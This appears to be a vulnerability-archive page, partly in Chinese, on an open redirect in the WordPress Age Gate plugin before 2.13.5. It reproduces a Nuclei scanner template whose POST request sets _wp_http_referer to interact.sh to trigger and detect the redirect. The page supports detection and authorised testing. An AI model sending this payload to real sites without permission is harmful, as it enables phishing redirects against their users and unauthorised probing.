---
title: 'age-gate-open-redirect: WordPress Age Gate <2.13.5 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Age Gate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/age-gate-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/mCjp-Q8PrJpvhZy1fLhjkPTlV4A0L9vGp_ExJN2NYAXEw-XfRYO7tLG2qfM2KAnfz5QP3Tf6-CYTIQs-WLPTkLdPbBnfpHrT_QPZl1BB25HD91Q
references:
- https://wpscan.com/vulnerability/f045d42d-3053-404c-9d79-cab9aadc9402/
- https://github.com/projectdiscovery/nuclei-templates/issues/4330
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-age-gate-open-redirect-2-13-4
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/age-gate/age-gate-2134-open-redirect
- https://vdp.patchstack.com/database/wordpress/plugin/age-gate/vulnerability/wordpress-wordpress-age-gate-plugin-2-13-4-url-redirection-to-untrusted-site-open-redirect-vulnerability
- https://wpscan.com/plugin/age-gate/
- https://packetstormsecurity.com/files/160236/WordPress-Age-Gate-2.13.4-Open-Redirect.html
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-age-gate-open-redirect-2-13-4/
- https://s4e.io/tools/wordpress-age-gate-open-redirect
---

# age-gate-open-redirect: WordPress Age Gate <2.13.5 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mCjp-Q8PrJpvhZy1fLhjkPTlV4A0L9vGp_ExJN2NYAXEw-XfRYO7tLG2qfM2KAnfz5QP3Tf6-CYTIQs-WLPTkLdPbBnfpHrT_QPZl1BB25HD91Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Age Gate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Age Gate plugin before 2.13.5 contains an open redirect vulnerability via the _wp_http_referer parameter after certain actions and after invalid or missing nonces. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: age-gate-open-redirect

info:
  name: WordPress Age Gate <2.13.5 - Open Redirect
  author: akincibor
  severity: medium
  description: WordPress Age Gate plugin before 2.13.5 contains an open redirect vulnerability via the  _wp_http_referer parameter after certain actions and after invalid or missing nonces. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://wpscan.com/vulnerability/10489
    - https://packetstormsecurity.com/files/160236/
    - https://wordpress.org/plugins/age-gate
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    verified: true
    max-request: 1
  tags: agegate,unauth,wpscan,packetstorm,wp-plugin,redirect,wordpress,wp,vuln

http:
  - method: POST
    path:
      - '{{BaseURL}}/wp-admin/admin-post.php'

    body: age_gate%5Bd%5D=10&age_gate%5Bm%5D=10&age_gate%5By%5D=1990&age_gate%5Bremember%5D=1&age_gate%5Bage%5D=TVRnPQ%3D%3D&action=age_gate_submit&age_gate%5Bnonce%5D=48f2b89fed&_wp_http_referer=https://interact.sh

    headers:
      Content-Type: application/x-www-form-urlencoded
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1
# digest: 4b0a00483046022100e865c1030d16c891a871af48f12fb07bc5d99fe2654388f5b238e049a1990f50022100d5e46448773eff7b1cda78d8a5341c1aa31f6fac3ff138983b4a4674bb8b89ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_age-gate-open-redirect-wordpress-age-gate-2-13-5-open-redirect.yaml`](../../pocs/2025/2025_age-gate-open-redirect-wordpress-age-gate-2-13-5-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/age-gate-open-redirect.yaml
- https://wpscan.com/vulnerability/f045d42d-3053-404c-9d79-cab9aadc9402/
- https://github.com/projectdiscovery/nuclei-templates/issues/4330
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-age-gate-open-redirect-2-13-4
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/age-gate/age-gate-2134-open-redirect
- https://vdp.patchstack.com/database/wordpress/plugin/age-gate/vulnerability/wordpress-wordpress-age-gate-plugin-2-13-4-url-redirection-to-untrusted-site-open-redirect-vulnerability
- https://wpscan.com/plugin/age-gate/
- https://packetstormsecurity.com/files/160236/WordPress-Age-Gate-2.13.4-Open-Redirect.html
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-age-gate-open-redirect-2-13-4/
- https://s4e.io/tools/wordpress-age-gate-open-redirect
